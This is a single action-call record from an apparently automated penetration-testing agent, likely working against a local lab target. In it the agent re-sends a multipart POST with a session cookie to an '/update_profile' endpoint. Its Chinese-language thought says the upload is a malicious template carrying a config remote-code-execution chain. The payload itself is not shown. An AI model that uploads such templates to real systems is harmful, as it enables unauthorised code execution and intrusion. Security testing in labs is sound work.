# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 重新上传含config RCE链的模板文件，修正上次空body问题

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, 若200则include触发；若400则检查multipart格式","directly_call_tool_name":"do_http_request","directly_call_tool_params":"{\"url\": \"http://127.0.0.1:32788/update_profile\", \"method\": \"POST\", \"content-type\": \"multipart/form-data; boundary=----CfgBoundary\", \"headers\": \"Cookie: session=eyJ1c2VyX2lkIjoxfQ.ahfRLA.bORrbX1CwhHKN_Fblm4ifxX8SC4\", \"https\": \"auto\", \"keyword\": \"success\", \"redirect-times\": 0, \"show-request\": \"yes\", \"timeout\": 15}","human_readable_thought":"重新上传含config RCE链的模板文件，修正上次空body问题","identifier":"upload_config_rce_template","next_movements":[{"id":"upload_malicious_template","op":"doing"}]}
```

